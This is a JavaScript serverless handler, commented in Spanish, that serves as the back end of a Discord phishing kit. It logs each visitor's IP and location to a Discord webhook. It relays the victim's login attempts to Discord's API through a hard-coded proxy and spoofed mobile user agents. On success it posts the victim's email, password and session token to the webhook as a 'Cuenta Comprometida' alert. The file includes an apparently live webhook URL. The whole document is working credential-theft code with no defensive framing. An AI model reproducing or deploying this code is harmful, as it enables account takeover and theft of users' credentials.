import fetch from 'node-fetch';
import { HttpsProxyAgent } from 'https-proxy-agent';

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { action, email, password, token, mfaCode, extraData, targetBody } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  const getIpInfo = async () => {
    try {
      const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp`);
      const d = await r.json();
      if (d.status === 'success') return `${d.city}, ${d.country} (${d.isp})`;
    } catch(e) {}
    return 'Desconocida';
  };

  // 1. VISITA
  if (action === 'visit') {
    const loc = await getIpInfo();
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: '👁️ Radar',
        embeds: [{ title: 'Nuevo Visitante', color: 0x3498DB, fields: [{ name: 'IP', value: ip }, { name: 'Ubicación', value: loc }], timestamp: new Date().toISOString() }]
      })
    }).catch(() => {});
    return res.status(200).json({ ok: true });
  }

  // 2. CARRERA DE MÉTODOS (RACE CONDITION)
  if (action === 'proxy') {
    const endpoint = targetBody.endpoint;
    const body = targetBody.body;
    const url = `https://discord.com/api/v9${endpoint}`;
    const bodyStr = JSON.stringify(body);

    // Método A: Proxy
    const tryProxy = async () => {
      const agent = new HttpsProxyAgent('http://103.152.112.162:80'); // Proxy de respaldo
      const r = await fetch(url, { method: 'POST', agent, headers: { 'Content-Type': 'application/json' }, body: bodyStr });
      if (r.status === 502 || r.status === 503) throw new Error('Proxy caido');
      return await r.json();
    };

    // Método B: Android
    const tryAndroid = async () => {
      const r = await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json', 'User-Agent': 'Discord-Android/213000 (Android 13; SM-S918B)' }, body: bodyStr });
      if (r.status === 502 || r.status === 503) throw new Error('Android fallo');
      return await r.json();
    };

    // Método C: iOS
    const tryIOS = async () => {
      const r = await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json', 'User-Agent': 'Discord-iOS/213000 (iPhone14,5; iOS 16.0)' }, body: bodyStr });
      if (r.status === 502 || r.status === 503) throw new Error('iOS fallo');
      return await r.json();
    };

    try {
      // El primero que responda gana.
      const data = await Promise.any([tryProxy(), tryAndroid(), tryIOS()]);
      
      // Determinamos el status code basado en la respuesta de Discord
      if (data.token || data.mfa) return res.status(200).json(data);
      if (data.captcha_key) return res.status(400).json(data);
      if (data.message) return res.status(401).json(data); // Credenciales inválidas
      
      return res.status(400).json(data);
    } catch (e) {
      return res.status(500).json({ error: 'all_methods_failed' });
    }
  }

  // 3. LOGIN EXITOSO
  if (email && password && token) {
    const loc = await getIpInfo();
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: 'Nitro Logger 🛡️',
        embeds: [{
          title: '🎣 Cuenta Comprometida',
          color: 0x00FF00,
          fields: [
            { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
            { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
            { name: 'Token', value: `\`\`\`${token}\`\`\``, inline: false },
            { name: 'IP', value: `${ip} (${loc})`, inline: true }
          ],
          timestamp: new Date().toISOString()
        }]
      })
    }).catch(() => {});
    return res.status(200).json({ success: true });
  }

  return res.status(400).json({ error: 'unknown_action' });
}
